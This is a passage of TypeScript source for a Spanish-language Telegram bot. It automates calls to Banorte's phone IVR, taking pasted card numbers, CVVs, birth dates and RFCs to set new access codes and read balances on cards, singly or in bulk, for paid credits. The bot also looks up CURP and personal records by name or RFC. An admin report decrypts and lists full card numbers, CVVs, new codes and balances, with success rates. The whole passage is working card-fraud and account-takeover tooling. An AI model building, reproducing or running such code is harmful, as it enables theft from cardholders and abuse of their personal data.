        username: fmtUser(log.telegramUserId),
        timestamp: fmtTimestamp(log.createdAt),
        clave: clave ?? undefined,
        cardLine: formatReportCardLine({ ...log, ...(st ?? {}) }),
        balanceText: st?.balanceText,
        name,
      }));
    } else {
      lines.push(formatReportFailure({
        username: fmtUser(log.telegramUserId),
        timestamp: fmtTimestamp(log.createdAt),
        cardLine: formatReportCardLine({ ...log, ...(st ?? {}) }),
        reason: st?.failReason ?? log.errorMessage,
      }));
    }

    entries.push(lines.join("\n"));
  }

  const dateStr = new Date().toISOString().slice(0, 19).replace(/[T:]/g, "-");
  const reportParts = splitReportEntries(entries);
  for (const [index, part] of reportParts.entries()) {
    const suffix = reportParts.length > 1
      ? `-parte-${index + 1}-de-${reportParts.length}`
      : "";
    await sendDocumentQueued(
      chatId,
      {
        source: Buffer.from(part, "utf-8"),
        filename: `reporte-banorte-${dateStr}${suffix}.txt`,
      },
    );
  }
});

// ---------------------------------------------------------------------------
// /registros — historial completo de claves generadas (solo admin)
// ---------------------------------------------------------------------------
bot.command("registros", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  if (!isAdmin(ctx.from?.id)) {
    await ctx.reply("🚫 Este comando es solo para el administrador.", { parse_mode: "Markdown" });
    return;
  }
  const chatId = String(ctx.chat?.id);

  await ctx.reply("⏳ Generando registro…");

  // 1. Todos los intentos de clave, ordenados para agruparlos por tarjeta y
  // contar cada tarjeta una sola vez aunque haya tenido muchos reintentos.
  const todosLosLogs = await db
    .select()
    .from(callLogsTable)
    .where(eq(callLogsTable.callType, "clave"))
    .orderBy(desc(callLogsTable.id));

  if (todosLosLogs.length === 0) {
    await ctx.reply("📭 No hay registros de claves todavía.");
    return;
  }

  type ReportState = Record<string, unknown> & {
    succeeded?: boolean;
    failReason?: string;
    lastSpeech?: string;
  };
  type ReportCategory = "success" | "ivr_data" | "bot";

  const getReportState = (log: {
    questionState: unknown;
  }): ReportState | null => log.questionState as ReportState | null;

  const classifyReportLog = (log: {
    status: string;
    errorMessage: string | null;
    questionState: unknown;
  }): ReportCategory => {
    const state = getReportState(log);
    if (state?.succeeded === true) return "success";

    // status=error, un error guardado o una llamada sin respuesta reconocible
    // se consideran fallas internas/operativas del bot.
    if (
      log.status === "error" ||
      Boolean(log.errorMessage) ||
      (!state?.lastSpeech && !state?.failReason)
    ) {
      return "bot";
    }

    // Incluye servicio no disponible, tarjeta bloqueada, número inválido y
    // respuestas que el IVR rechazó por datos capturados.
    return "ivr_data";
  };

  type CardReport = {
    key: string;
    logs: typeof todosLosLogs;
    latest: (typeof todosLosLogs)[number];
    successLog?: (typeof todosLosLogs)[number];
  };

  const cardsByKey = new Map<string, CardReport>();
  for (const log of todosLosLogs) {
    // Usar el número completo descifrado cuando esté disponible evita juntar
    // tarjetas distintas que compartan los últimos cuatro dígitos. Los
    // registros antiguos sin extensión descifrable usan los últimos cuatro.
    const fullCard = decryptField(log.extension);
    const key = fullCard
      ? `card:${fullCard}`
      : `last4:${log.cardLast4 ?? `unknown:${log.id}`}`;
    let card = cardsByKey.get(key);
    if (!card) {
      card = { key, logs: [], latest: log };
      cardsByKey.set(key, card);
    }
    card.logs.push(log);
    if (!card.successLog && classifyReportLog(log) === "success") {
      card.successLog = log;
    }
  }

  // Como todosLosLogs está ordenado del más reciente al más antiguo, el orden
  // de inserción de este arreglo también representa las tarjetas más recientes.
  const cardReports = [...cardsByKey.values()];
  const recentCards = cardReports.slice(0, 20);

  const countCategories = (cards: CardReport[]) => {
    const counts: Record<ReportCategory, number> = {
      success: 0,
      ivr_data: 0,
      bot: 0,
    };
    for (const card of cards) {
      // Una sola llamada exitosa convierte la tarjeta completa en positiva.
      const category = card.successLog
        ? "success"
        : classifyReportLog(card.latest);
      counts[category] += 1;
    }
    return counts;
  };

  const recentCounts = countCategories(recentCards);
  const totalCounts = countCategories(cardReports);
  const formatPct = (value: number, total: number) =>
    total > 0 ? `${((value / total) * 100).toFixed(1)}%` : "0.0%";

  // 2. Para cada tarjeta exitosa reciente, buscar el último saldo registrado.
  const exitosos = recentCards
    .map((card) => card.successLog)
    .filter((log): log is (typeof todosLosLogs)[number] => Boolean(log));
  const last4Set = [...new Set(exitosos.map((r) => r.cardLast4).filter(Boolean))] as string[];
  const saldoMap = new Map<string, string>(); // last4 → balanceText

  if (last4Set.length > 0) {
    const saldoLogs = await db
      .select({ cardLast4: callLogsTable.cardLast4, questionState: callLogsTable.questionState })
      .from(callLogsTable)
      .where(
        and(
          eq(callLogsTable.callType, "saldo"),
          isNotNull(callLogsTable.cardLast4),
        ),
      )
      .orderBy(desc(callLogsTable.id));

    for (const s of saldoLogs) {
      const last4 = s.cardLast4!;
      if (!saldoMap.has(last4)) {
        const bal = (s.questionState as Record<string, unknown> | null)?.["balanceText"] as string | undefined;
        if (bal) saldoMap.set(last4, bal);
      }
    }
  }

  // 3. Helpers de formato
  const fmtDate = (d: Date) => {
    const tmp = new Date(d.toLocaleString("en-US", { timeZone: "America/Mexico_City" }));
    const dd  = String(tmp.getDate()).padStart(2, "0");
    const mm  = String(tmp.getMonth() + 1).padStart(2, "0");
    const hh  = String(tmp.getHours()).padStart(2, "0");
    const min = String(tmp.getMinutes()).padStart(2, "0");
    return `${dd}/${mm}/${tmp.getFullYear()} ${hh}:${min}`;
  };

  const parseExp = (raw: string | null | undefined) => {
    const c = (raw ?? "").replace(/\D/g, "");
    return c.length >= 4 ? `${c.slice(0, 2)}/${c.slice(2, 4)}` : "??/??";
  };

  const categoryLabel = (category: ReportCategory) => {
    if (category === "success") return "✅ Clave generada correctamente";
    if (category === "ivr_data") return "⚠️ Fallo del IVR / datos capturados";
    return "🛠 Falla del bot";
  };

  const failureReason = (log: (typeof todosLosLogs)[number]) => {
    const state = getReportState(log);
    const reason = state?.failReason;
    if (reason === "service_unavailable") return "Banorte no disponible";
    if (reason === "card_blocked") return "Tarjeta bloqueada / transferencia";
    if (reason === "card_invalid") return "Número de tarjeta rechazado";
    if (reason === "clave_block") return "Bloqueo de clave";
    if (log.status === "error" || log.errorMessage) return "Error interno o de conexión";
    const speech = String(state?.lastSpeech ?? "").replace(/\s+/g, " ").trim();
    return speech ? speech.slice(0, 120) : "Sin respuesta identificable";
  };

  // 4. Generar líneas del documento
  const lines: string[] = [
    "REPORTE DE CLAVES BANORTE",
    `Generado: ${fmtDate(new Date())}`,
    `Detalle: últimas ${recentCards.length} tarjetas únicas`,
    "═══════════════════════════════════════",
    "",
    "EFECTIVIDAD DE LAS ÚLTIMAS 20 TARJETAS",
    `✅ Generadas correctamente: ${recentCounts.success}/${recentCards.length} (${formatPct(recentCounts.success, recentCards.length)})`,
    `⚠️ Fallos del IVR o datos capturados: ${recentCounts.ivr_data}/${recentCards.length} (${formatPct(recentCounts.ivr_data, recentCards.length)})`,
    `🛠 Fallas del bot: ${recentCounts.bot}/${recentCards.length} (${formatPct(recentCounts.bot, recentCards.length)})`,
    "",
    `EFECTIVIDAD HISTÓRICA (${cardReports.length} tarjetas únicas)`,
    `✅ Generadas correctamente: ${totalCounts.success}/${cardReports.length} (${formatPct(totalCounts.success, cardReports.length)})`,
    `⚠️ Fallos del IVR o datos capturados: ${totalCounts.ivr_data}/${cardReports.length} (${formatPct(totalCounts.ivr_data, cardReports.length)})`,
    `🛠 Fallas del bot: ${totalCounts.bot}/${cardReports.length} (${formatPct(totalCounts.bot, cardReports.length)})`,
    "═══════════════════════════════════════",
    "",
  ];

  for (const card of recentCards) {
    // Si alguna llamada de la tarjeta fue exitosa, reportar esa llamada como
    // positiva aunque haya habido varios intentos fallidos antes.
    const log = card.successLog ?? card.latest;
    const st    = log.questionState as Record<string, unknown> | null;
    const category = card.successLog ? "success" : classifyReportLog(card.latest);
    const last4 = log.cardLast4 ?? "????";
    lines.push(`#${log.id} · ****${last4} · ${fmtDate(log.createdAt)} · ${card.logs.length} intento(s)`);
    lines.push(categoryLabel(category));

    if (category === "success") {
      const card  = decryptField(log.extension) ?? `****${last4}`;
      const exp   = parseExp(decryptField(log.cardExpiry));
      const cvv   = decryptField(log.cardCvv)  ?? "???";
      const clave = decryptField(log.newClave) ?? (st?.["claveForAdmin"] as string | undefined) ?? "???";
      const bal   = saldoMap.get(last4);
      lines.push(`  Tarjeta: ${card} · Venc: ${exp} · CVV: ${cvv}`);
      lines.push(`  Clave: ${clave}`);
      if (bal) {
        const formatted = formatBalanceMessage(bal);
        const m = /\$([\d,]+(?:\.\d+)?)/.exec(formatted);
        lines.push(`  Saldo: ${m ? `$${m[1]} MXN` : formatted.split("\n")[0]!}`);
      }
    } else {
      lines.push(`  Motivo: ${failureReason(log)}`);
    }
    lines.push("───────────────────────────────────────");
    lines.push("");
  }

  const dateStr = new Date().toISOString().slice(0, 10);
  await sendDocumentQueued(
    chatId,
    {
      source: Buffer.from(lines.join("\n"), "utf-8"),
      filename: `registros-ultimas-tarjetas-${dateStr}.txt`,
    },
  );
});

/**
 * Fragmento del estado de una llamada /saldo que usa el bot para
 * inyectar un código en vivo vía Telegram.
 */
interface SaldoLiveCodeState {
  phase?: string;
  retries?: Record<string, number>;
  liveCode?: { waitingSince: string; value?: string };
}

async function findCallAwaitingLiveCode(chatId: string) {
  const rows = await db
    .select()
    .from(callLogsTable)
    .where(
      and(
        eq(callLogsTable.chatId, chatId),
        eq(callLogsTable.callType, "saldo"),
        eq(callLogsTable.status, "initiated"),
      ),
    )
    .orderBy(desc(callLogsTable.id))
    .limit(5);
  return rows.find((row) => {
    const state = row.questionState as SaldoLiveCodeState | null;
    return state?.liveCode?.waitingSince && !state.liveCode.value;
  });
}

bot.on("message", async (ctx) => {
  if (!(await ensureAuthorized(ctx))) return;
  const text = getText(ctx).trim();
  // El estado, progreso y resultado de cada consulta pertenecen al usuario,
  // no al grupo donde pudo haber escrito el comando. Usar el ID privado evita
  // que todos los integrantes del grupo vean barras, saldos y reportes.
  const chatId = String(ctx.from?.id);

  // Los comandos (texto que empieza con /) los manejan sus propios handlers.
  // Sin este guard, el handler de mensajes los intercepta cuando hay un wizard
  // activo y los parsea como datos del wizard.
  if (text.startsWith("/")) return;

  // --- Wizard /curp activo ---
  if (curpWizards.has(chatId)) {
    const prefixes = parseCurpPrefixes(text);
    const nameQueries = prefixes ? null : parseCurpNameQueries(text);
    if (!prefixes && !nameQueries) {
      await ctx.reply(
        `❌ Envía hasta ${MAX_CURP_BATCH} nombres completos, uno por línea, o hasta ${MAX_CURP_BATCH} RFC10 o RFC completos.\n\n` +
        "Ejemplo por nombre:\nMARÍA LÓPEZ PÉREZ\nJUAN CARLOS GARCÍA RUIZ\n" +
        "Ejemplo por RFC: LOPM900101\n\n/cancelar para salir",
      );
      return;
    }
    curpWizards.delete(chatId);
    if (nameQueries) {
      const names = nameQueries.map((query) => query.fullName);
      await ctx.reply(
        `🔍 Buscando CURP para ${names.length} nombre${names.length === 1 ? "" : "s"}…\n` +
        "La base es grande; te enviaré el resultado cuando termine.",
      );
      void sendCurpNameLookup(chatId, names).catch((error) => {
        logger.error({ err: error }, "failed to send CURP name lookup result");
      });
      return;
    }
    if (!prefixes) return;
    await ctx.reply(`🔍 Buscando ${prefixes.length} RFC…`);
    await ctx.reply(formatCurpResults(await lookupIonosCurps(prefixes)));
    return;
  }

  // --- Wizard /datos activo ---
  if (datosWizards.has(chatId)) {
    const query = parseDatosQuery(text);
    if (!query) {
      await ctx.reply(
        "❌ Formato incorrecto.\n\n" +
        "Incluye en el texto un nombre completo y un RFC10 o RFC completo.\n" +
        "Ejemplo: Nombre: MARÍA LÓPEZ PÉREZ | RFC: LOPM900101ABC\n\n" +
        "/cancelar para salir",
      );
      return;
    }
    datosWizards.delete(chatId);
    await ctx.reply("🔍 Buscando coincidencia exacta…");
    const person = await lookupIonosPerson(query.fullName, query.rfcPrefix);
    await ctx.reply(
      person
        ? formatDatosResult(query.fullName, person)
        : "❌ No se encontró una coincidencia única con ese nombre completo y RFC.",
    );
    return;
  }

  // --- Wizard /ss (tarjeta única) activo ---
  const ssSaldoWizard = ssSaldoWizards.get(chatId);
  if (ssSaldoWizard) {
    const parsed = parseSaldoLine(text);
    if (!parsed) {
      await ctx.reply(
        "⚠️ Necesito una tarjeta válida. Intentá de nuevo 👇\n" +
        "`4189140059559905`\n" +
        "`4189140059559905|04|27|123|NOMBRE COMPLETO`\n\n" +
        "o mandá /cancelar ❌",
        { parse_mode: "Markdown" },
      );
      return;
    }
    ssSaldoWizards.delete(chatId);
    const card = parsed.card;
    const userId = String(ctx.from?.id);
    const [ssUserClaveEnc, ssDbGlobalClave] = await Promise.all([
      getUserDefaultClave(userId),
      getIvrAccessCode(),
    ]);
    const ssEffectiveClave =
      (ssUserClaveEnc ? decryptField(ssUserClaveEnc) : null)
      ?? ssDbGlobalClave
      ?? config.ivrAccessCode;
    if (!ssEffectiveClave) {
      await ctx.reply("⚠️ No tienes clave configurada. Usá /saldo para generarla automáticamente ✨", { parse_mode: "Markdown" });
      return;
    }
    if (!isAdmin(ctx.from?.id)) {
      const charged = await deductUserCredits(userId, SALDO_COST);
      if (!charged) {
        await ctx.reply(
          `❌ Sin créditos suficientes. Necesitás al menos *${SALDO_COST}* crédito.\n\n💳 Cargalos con /cargar`,
          { parse_mode: "Markdown" },
        );
        return;
      }
    }
    try {
      const fromNumbers = await getFromNumbers();
      const sid = await initiateCall({
        telegramUserId: userId,
        chatId,
        extension: card,
        includeToken: true,
        callType: "saldo",
        fromNumber: fromNumbers[0],
        cardExpiry: parsed.expiry?.replace("/", ""),
        cardCvv: parsed.cvv,
        initialQuestionState: {
          saldoResultFormat: "detailed",
          rfcForAdmin: parsed.rfc ? encryptField(parsed.rfc) : undefined,
          ageForAdmin: parsed.age ? encryptField(parsed.age) : undefined,
          cardholderNameForAdmin: parsed.cardholderName
            ? encryptField(parsed.cardholderName)
            : undefined,
        },
      });
      logger.info({ sid, card: card.slice(-4) }, "ss saldo via wizard initiated");
      await startCallProgress(sid, chatId, "saldo", card.slice(-4));
    } catch (err) {
      await refundUserCredits(userId, SALDO_COST).catch(() => {});
      if (err instanceof NoLineConfiguredError) {
        await ctx.reply("⚠️ No hay número configurado. Contactá al admin.", { parse_mode: "Markdown" });
        return;
      }
      logger.error({ err }, "ss wizard: failed to initiate saldo call");
      const reason = describeTwilioError(err);
      await ctx.reply(
        `❌ No se pudo iniciar la llamada.${reason ? `\n\n*Motivo:* ${reason}` : ""}`,
        { parse_mode: "Markdown" },
      );
    }
    return;
  }

  // --- Wizard masivo de saldo (/mass) activo ---
  const massSaldoWizard = massSaldoWizards.get(chatId);
  if (massSaldoWizard) {
    const lines = text.split("\n").map((l) => l.trim()).filter(Boolean);
    const cards: ParsedSaldoLine[] = [];
    const invalid: string[] = [];
    for (const line of lines) {
      // Acepta tarjeta sola o formato completo; conserva metadata para el resultado.
      const cardParsed = parseSaldoLine(line);
      if (cardParsed) {
        cards.push(cardParsed);
      } else {
        invalid.push(line.slice(0, 25));
      }
    }
    if (cards.length === 0) {
      await ctx.reply(
        "❌ No encontré tarjetas válidas. Cada línea debe ser un número de 16 dígitos " +
        "(sola o en formato `tarjeta|mes|año|CVV`).\n\nPegá de nuevo o mandá /cancelar.",
        { parse_mode: "Markdown" },
      );
      return;
    }
    if (invalid.length > 0) {
      await ctx.reply(
        `⚠️ Ignoré ${invalid.length} línea(s) con formato no reconocido.\nProcesando las *${cards.length}* válida(s)...`,
        { parse_mode: "Markdown" },
      );
    }

    massSaldoWizards.delete(chatId);
    const userId = String(ctx.from?.id);

    if (!isAdmin(ctx.from?.id)) {
      const totalCost = cards.length * SALDO_COST;
      const charged = await deductUserCredits(userId, totalCost);
      if (!charged) {
        await ctx.reply(
          `❌ Sin créditos. Necesitás *${totalCost.toFixed(2)}* créditos para ${cards.length} tarjeta(s).`,
          { parse_mode: "Markdown" },
        );
        return;
      }
    }

    // Excluir tarjetas bloqueadas antes de lanzar llamadas.
    const blockedInMass = cards.filter(c => isCardBlocked(c.card.slice(-4)));
    const cardsToCall  = cards.filter(c => !isCardBlocked(c.card.slice(-4)));

    if (blockedInMass.length > 0) {
      if (!isAdmin(ctx.from?.id)) {
        await refundUserCredits(userId, blockedInMass.length * SALDO_COST);
      }
      await ctx.reply(
        `🚫 *${blockedInMass.length}* tarjeta(s) bloqueada(s) omitidas:\n` +
        blockedInMass.map(c => `  • \`****${c.card.slice(-4)}\``).join("\n") +
        "\n\nEstas tarjetas transfirieron a ejecutivo en llamadas anteriores y no se pueden saldear automáticamente.",
        { parse_mode: "Markdown" },
      );
    }

    if (cardsToCall.length === 0) {
      await ctx.reply("❌ No quedan tarjetas por consultar.");
      return;
    }

    const fromNumbers = await getFromNumbers();

    const results = await Promise.allSettled(
      cardsToCall.map((card, i) =>
        initiateCall({
          telegramUserId: userId,
          chatId,
          extension: card.card,
          includeToken: true,
          callType: "saldo",
          fromNumber: fromNumbers[i % fromNumbers.length],
          cardExpiry: card.expiry?.replace("/", ""),
          cardCvv: card.cvv,
          initialQuestionState: {
            saldoResultFormat: "detailed",
            rfcForAdmin: card.rfc ? encryptField(card.rfc) : undefined,
            ageForAdmin: card.age ? encryptField(card.age) : undefined,
            cardholderNameForAdmin: card.cardholderName
              ? encryptField(card.cardholderName)
              : undefined,
          },
        }),
      ),
    );

    const launchedSids: string[] = [];
    const failLines: string[] = [];
    for (let i = 0; i < results.length; i++) {
      const r = results[i]!;
      if (r.status === "fulfilled") {
        launchedSids.push(r.value);
      } else {
        if (!isAdmin(ctx.from?.id)) await refundUserCredits(userId, SALDO_COST);
        const reason = describeTwilioError(r.reason);
        failLines.push(`\`****${cardsToCall[i]!.card.slice(-4)}\`: ${reason ?? "error desconocido"}`);
      }
    }

    // Registrar el batch con los SIDs exactos para detectar si la clave fue rechazada masivamente.
    if (launchedSids.length > 0) registerMassBatch(chatId, launchedSids);
    const ok = launchedSids.length;

    let msg = `✅ *${ok}* llamada(s) de saldo iniciada(s)`;
    if (failLines.length > 0)
      msg += `\n❌ ${failLines.length} fallaron:\n${failLines.map((l) => `  • ${l}`).join("\n")}`;
    await ctx.reply(msg, { parse_mode: "Markdown" });
    return;
  }

  // --- Wizard /masaldo (combo masivo clave+saldo) activo ---
  const masaldoWizard = masaldoWizards.get(chatId);
  if (masaldoWizard) {
    const lines = text.split("\n").map((l) => l.trim()).filter(Boolean);
    const entries: Array<{
      card: string; expiry: string; cvv: string;
      birthDate: string; age: string; postalCode: string;
      rfc: string;
      cardholderName?: string;
    }> = [];
    const errors: string[] = [];

    for (let i = 0; i < lines.length; i++) {
      const d = parseMasaldoLine(lines[i]!);
      if (!d) {
        errors.push(`Línea ${i + 1}: formato inválido — usá \`tarjeta/mm/aa/CVV RFC [CP]\``);
      } else {
        entries.push(d);
      }
    }

    if (entries.length === 0) {
      await ctx.reply(
        "❌ No encontré líneas válidas.\n\n" +
        "Cada línea: `tarjeta/mm/aa/CVV RFC [CP]`\n\nPegá de nuevo o mandá /cancelar.",
        { parse_mode: "Markdown" },
      );
      return;
    }

    if (errors.length > 0) {
      await ctx.reply(
        `⚠️ ${errors.length} línea(s) ignorada(s):\n${errors.map((e) => `  • ${e}`).join("\n")}\n\nProcesando las ${entries.length} válida(s)...`,
        { parse_mode: "Markdown" },
      );
    }

    masaldoWizards.delete(chatId);
    const userId = String(ctx.from?.id);

    const [configuredNip, fixedNewClave, masaldoUserClaveEnc] = await Promise.all([
      getFixedNip(),
      getFixedNewClave(),
      getUserDefaultClave(userId),
    ]);
    // El NIP es fijo para toda la operación; la config solo lo sobreescribe.
    const fixedNip = configuredNip || FIXED_CLAVE_NIP;
    const masaldoNewClave = masaldoUserClaveEnc
      ? (decryptField(masaldoUserClaveEnc) ?? fixedNewClave)
      : fixedNewClave;

    if (!masaldoNewClave) {
      await ctx.reply(
        "⚠️ Clave no configurada.\n" +
        "Configurá tu clave personal con `/miclave XXXXXX`, o pedile al admin que use `/fijos clave XXXXXX`.",
        { parse_mode: "Markdown" },
      );
      return;
    }

    if (!isAdmin(ctx.from?.id)) {
      const totalCost = entries.length * (CLAVE_COST + SALDO_COST);
      const charged = await deductUserCredits(userId, totalCost);
      if (!charged) {
        await ctx.reply(
          `❌ Sin créditos. Necesitás *${totalCost.toFixed(2)}* créditos para ${entries.length} tarjeta(s).`,
          { parse_mode: "Markdown" },
        );
        return;
      }
    }

    // Excluir tarjetas bloqueadas antes de lanzar llamadas.
    const blockedEntries      = entries.filter(e => isCardBlocked(e.card.slice(-4)));
    let   entriesToLaunch     = entries.filter(e => !isCardBlocked(e.card.slice(-4)));

    if (blockedEntries.length > 0) {
      if (!isAdmin(ctx.from?.id)) {
        await refundUserCredits(userId, blockedEntries.length * (CLAVE_COST + SALDO_COST));
      }
      await ctx.reply(
        `🚫 *${blockedEntries.length}* tarjeta(s) bloqueada(s) omitidas:\n` +
        blockedEntries.map(e => `  • \`****${e.card.slice(-4)}\``).join("\n") +
        "\n\nEstas tarjetas transfirieron a ejecutivo en llamadas anteriores y no se pueden saldear automáticamente.",
        { parse_mode: "Markdown" },
      );
    }

    // Excluir tarjetas que ya tienen clave generada exitosamente en el historial.
    if (entriesToLaunch.length > 0) {
      const histChecks = await Promise.all(
        entriesToLaunch.map(e => getCardClaveHistory(e.card.slice(-4)).then(h => ({ e, h }))),
      );
      const alreadyClavedEntries = histChecks.filter(x => x.h.hasClave).map(x => x.e);
      entriesToLaunch = histChecks.filter(x => !x.h.hasClave).map(x => x.e);

      if (alreadyClavedEntries.length > 0) {
        if (!isAdmin(ctx.from?.id)) {
          await refundUserCredits(userId, alreadyClavedEntries.length * (CLAVE_COST + SALDO_COST));
        }
        const lines = histChecks
          .filter(x => x.h.hasClave)
          .map(x => {
            const [month, year] = x.e.expiry.split("/");
            const cardData = `${x.e.card}|${month}|${year}|${x.e.cvv}`;
            const balPart = x.h.lastBalance
              ? ` — último saldo: ${formatBalanceMessage(x.h.lastBalance).replace(/^💰\s*tu saldo es\s*/i, "💰")}`
              : "";
            if (ctx.from?.id === PRIMARY_ADMIN_ID) {
              const consultation = x.h.lastConsultation;
              const consultedBy = consultation
                ? `\n  Consultado por ${consultation.username ? `@${consultation.username}` : consultation.userId} ` +
                  formatConsultationDate(consultation.createdAt)
                : "";
              return `  💳\`${cardData}\`${balPart}${consultedBy}`;
            }
            return `  • \`${cardData}\`${balPart}`;
          });
        await ctx.reply(
          "⚠️ *ATENCIÓN: ESTAS TARJETAS YA TENÍAN UNA CLAVE ASIGNADA ANTERIORMENTE:*\n\n" +
          lines.join(ctx.from?.id === PRIMARY_ADMIN_ID ? "\n\n" : "\n"),
          { parse_mode: "Markdown" },
        );
      }
    }

    if (entriesToLaunch.length === 0) {
      await ctx.reply("❌ No quedan tarjetas por procesar.");
      return;
    }

    const fromNumbers = await getFromNumbers();

    const results = await Promise.allSettled(
      entriesToLaunch.map(async (entry, i) => {
        const [expMonth, expYear] = entry.expiry.split("/");
        const [bDay, bMonth, bYear] = entry.birthDate.split("/");
        return initiateCall({
          telegramUserId: userId,
          chatId,
          extension: entry.card,
          includeToken: true,
          callType: "clave",
          cardExpiry:  `${expMonth}${expYear}`,
          cardCvv:     entry.cvv,
          cardNip:     fixedNip,
          birthDate:   `${bDay}${bMonth}${bYear}`,
          age:         entry.age,
          postalCode:  entry.postalCode || FIXED_CLAVE_CP,
          phone:       FIXED_CLAVE_PHONE,
          newClave:    masaldoNewClave,
          fromNumber:  fromNumbers[i % fromNumbers.length],
           initialQuestionState: {
             ...initialClaveState(),
        // Cada tarjeta del lote sale con un combo distinto para no fallar todas igual.
        comboIndex: i % CLAVE_COMBINATIONS.length,
        combo: CLAVE_COMBINATIONS[i % CLAVE_COMBINATIONS.length],
             pendingSaldo: true,
              saldoResultFormat: "detailed",
             rfcForAdmin: encryptField(entry.rfc ?? ""),
             ageForAdmin: encryptField(entry.age),
             cardholderNameForAdmin: entry.cardholderName ? encryptField(entry.cardholderName) : null,
           } as unknown as Record<string, unknown>,
        });
      }),
    );

    let ok = 0;
    const failLines: string[] = [];
    for (let i = 0; i < results.length; i++) {
      const r = results[i]!;
      if (r.status === "fulfilled") {
        ok++;
        await startCallProgress(r.value, chatId, "clave", entriesToLaunch[i]!.card.slice(-4), 0, true);
      } else {
        if (!isAdmin(ctx.from?.id)) await refundUserCredits(userId, CLAVE_COST + SALDO_COST);
        const reason = describeTwilioError(r.reason);
        failLines.push(`\`****${entriesToLaunch[i]!.card.slice(-4)}\`: ${reason ?? "error desconocido"}`);
      }
    }

    if (ok > 0) {
      registerMasaldoBatch(chatId, ok);
      await ctx.reply(
        `✅ *${ok}* combo(s) iniciado(s). Recibirás el resumen cuando todos terminen.`,
        { parse_mode: "Markdown" },
      );
    }
    if (failLines.length > 0) {
      await ctx.reply(
        `❌ ${failLines.length} fallaron:\n${failLines.map((l) => `  • ${l}`).join("\n")}`,
        { parse_mode: "Markdown" },
      );
    }
    return;
  }

  // --- Wizard de clave activo ---
  const wizard = claveWizards.get(chatId);
  if (wizard) {
    // Helper: lanzar la llamada de clave con los datos del wizard.
    // NIP y nueva clave son fijos (configurados con /fijos).
    const launchClave = async (): Promise<void> => {
      const userId = String(ctx.from?.id);
      const [configuredNip, fixedNewClave, userClaveEnc] = await Promise.all([
        getFixedNip(),
        getFixedNewClave(),
        getUserDefaultClave(userId),
      ]);
      const newClave = userClaveEnc
        ? (decryptField(userClaveEnc) ?? fixedNewClave)
        : fixedNewClave;
      // El NIP es fijo: la configuración solo puede sobreescribirlo.
      const fixedNip = configuredNip || FIXED_CLAVE_NIP;
      if (!newClave) {
        await ctx.reply(
          "⚠️ Clave no configurada.\n" +
          "Configurá tu clave personal con `/miclave XXXXXX`, o pedile al admin que use `/fijos clave XXXXXX`.",
          { parse_mode: "Markdown" },
        );
        return;
      }
      claveWizards.delete(chatId);
      // Verificar si esta tarjeta ya tiene clave generada exitosamente.
      {
        const hist = await getCardClaveHistory(wizard.card!.slice(-4));
        if (hist.hasClave) {
          await ctx.reply(alreadyClavedMsg(wizard.card!.slice(-4), hist.lastBalance), { parse_mode: "Markdown" });
          return;
        }
      }
      if (!isAdmin(ctx.from?.id)) {
        const cost = wizard.pendingSaldo ? CLAVE_COST + SALDO_COST : CLAVE_COST;
        const charged = await deductUserCredits(userId, cost);
        if (!charged) {
          const label = wizard.pendingSaldo ? `*${cost.toFixed(2)}* créditos (clave + saldo)` : `*${CLAVE_COST}* crédito`;
          await ctx.reply(
            `❌ Sin créditos suficientes. Necesitás al menos ${label}.\n\nPedile a un admin que te cargue con \`/creditos ${userId} 5\`.`,
            { parse_mode: "Markdown" },
          );
          return;
        }
      }
      const [expMonth, expYear] = wizard.expiry!.split("/");
      const [bDay, bMonth, bYear] = wizard.birthDate!.split("/");
      try {
        const fromNumbers = await getFromNumbers();
        const sid = await initiateCall({
          telegramUserId: userId,
          chatId,
          extension:  wizard.card!,
          includeToken: true,
          callType:   "clave",
          cardExpiry: `${expMonth}${expYear}`,
          cardCvv:    wizard.cvv!,
          cardNip:    fixedNip,
          birthDate:  `${bDay}${bMonth}${bYear}`,
          age:        wizard.age!,
          postalCode: wizard.postalCode || FIXED_CLAVE_CP,
          phone:      FIXED_CLAVE_PHONE,
          newClave:   newClave,
          fromNumber: fromNumbers[0],
          // El RFC es la fuente de la edad y se guarda cifrado para el reporte
          // admin. El nombre solo existe si vino en el bloque (datos de Ionos).
          initialQuestionState: {
            ...initialClaveState(),
            ...(wizard.pendingSaldo ? { pendingSaldo: true, saldoResultFormat: "detailed" } : {}),
            ...(wizard.rfc ? { rfcForAdmin: encryptField(wizard.rfc) } : {}),
            ...(wizard.age ? { ageForAdmin: encryptField(wizard.age) } : {}),
            ...(wizard.cardholderName
              ? { cardholderNameForAdmin: encryptField(wizard.cardholderName) }
              : {}),
          } as unknown as Record<string, unknown>,
        });
        logger.info({ sid, pendingSaldo: wizard.pendingSaldo ?? false }, "clave call initiated");
        await startCallProgress(sid, chatId, "clave", wizard.card!.slice(-4), 0, wizard.pendingSaldo ?? false);
      } catch (err) {
        const cost = wizard.pendingSaldo ? CLAVE_COST + SALDO_COST : CLAVE_COST;
        await refundUserCredits(userId, cost);
        if (err instanceof NoLineConfiguredError) {
          await ctx.reply("⚠️ No hay número configurado. Usá `/numero +525512345678`.", { parse_mode: "Markdown" });
          return;
        }
        logger.error({ err }, "failed to initiate clave call");
        const reason = describeTwilioError(err);
        await ctx.reply(
          `❌ No se pudo iniciar la llamada.${reason ? `\n\n*Motivo:* ${reason}` : ""}`,
          { parse_mode: "Markdown" },
        );
      }
    };

    // PASTE: aceptar tanto el bloque clásico como el formato simplificado
    // tarjeta/mm/aa/CVV RFC [CP] (igual que /masaldo).
    if (wizard.step === "paste") {
      // Intentar formato simplificado primero (una sola línea con todo)
      const masaldoParsed = parseMasaldoLine(text.split("\n").find(l => /\d{16}[|/]/.test(l)) ?? text);
      if (masaldoParsed) {
        wizard.card      = masaldoParsed.card;
        wizard.expiry    = masaldoParsed.expiry;
        wizard.cvv       = masaldoParsed.cvv;
        wizard.birthDate = masaldoParsed.birthDate;
        wizard.age       = masaldoParsed.age;
        wizard.postalCode = masaldoParsed.postalCode;
        wizard.rfc        = masaldoParsed.rfc;

        const summary = `✅ *Datos leídos:*\n` +
          `  💳 Tarjeta: \`****${wizard.card.slice(-4)}\`\n` +
          `  🎂 Nacimiento: \`${wizard.birthDate}\`\n` +
          `  🔢 Edad: \`${wizard.age}\`\n` +
          `  📮 CP: \`${wizard.postalCode}\`\n`;
        await ctx.reply(summary, { parse_mode: "Markdown" });
        await launchClave();
        return;
      }

      // Formato clásico: bloque con etiquetas
      const parsed   = parseClaveBlock(text);
      const cardLine = parseCardLine(text);

      if (!parsed.birthDate) {
        await ctx.reply(
